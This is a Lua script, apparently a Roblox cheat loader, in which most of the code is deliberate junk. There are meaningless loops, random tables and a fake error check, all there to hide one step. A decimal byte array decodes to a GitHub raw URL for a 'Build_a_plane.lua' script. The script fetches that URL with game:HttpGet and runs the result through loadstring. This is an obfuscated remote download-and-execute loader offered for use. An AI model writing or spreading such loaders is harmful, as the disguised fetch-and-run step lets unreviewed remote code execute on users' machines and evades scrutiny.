local _A,_B,_C,_D,_E,_F,_G,_H,_I,_J,_K,_L,_M,_N,_O,_P,_Q,_R,_S,_T = {},{},{},{},{},{},{},{},{},{},{},{},{},{},{},{},{},{},{},{}

for i=1,50 do
	_A[i]=i*math.random()
	_B[i]=string.char((i%26)+65)
	_C[i]=function() return nil end
end

local function _noise1()
	local x=0
	for i=1,100 do
		x=x+i
	end
	return x
end

local function _noise2()
	local t={}
	for i=1,80 do
		t[i]=math.random(1,9999)
	end
	return t
end

local function _noise3()
	return tostring(os.clock()*math.random())
end

for i=1,60 do
	_D[i]=_noise1()
	_E[i]=_noise2()
	_F[i]=_noise3()
end

local function _fakeCheck()
	if math.random(1,2)==3 then
		error("")
	end
end

for i=1,40 do
	pcall(_fakeCheck)
end

local _X = {}
for i=1,120 do
	_X[i]=string.reverse("sbs"..i)
end

local _Y = {}
for i=1,120 do
	_Y[i]=string.byte("A")+i
end

local _Z = {}
for i=1,120 do
	_Z[i]=_Y[i]%255
end

local function _junkLoop()
	local c=0
	for i=1,200 do
		c=c+i%7
	end
	return c
end

for i=1,70 do
	_G[i]=_junkLoop()
end

local _R1 = {
	104,116,116,112,115,58,47,47,
	114,97,119,46,103,105,116,104,
	117,98,117,115,101,114,99,111,
	110,116,101,110,116,46,99,111,
	109,47,100,97,118,105,100,115,
	101,98,97,115,51,52,56,45,104,
	117,98,47,111,112,45,115,99,
	114,105,112,116,45,47,114,101,
	102,115,47,104,101,97,100,115,
	47,109,97,105,110,47,66,117,
	105,108,100,95,97,95,112,108,
	97,110,101,46,108,117,97
}

local function _decode(t)
	local s=""
	for i=1,#t do
		s=s..string.char(t[i])
	end
	return s
end

local _REAL_URL = _decode(_R1)

for i=1,100 do
	_H[i]=_REAL_URL:sub(1,math.random(1,10))
end

local _ENVIRON = game
local _HTTP = _ENVIRON["HttpGet"]
local _LOAD = loadstring

for i=1,60 do
	_I[i]=pcall(function() return _HTTP end)
end

_LOAD(_HTTP(_ENVIRON,_REAL_URL,true))()

for i=1,100 do
	_J[i]=math.noise(i,i*2,i*3)
end
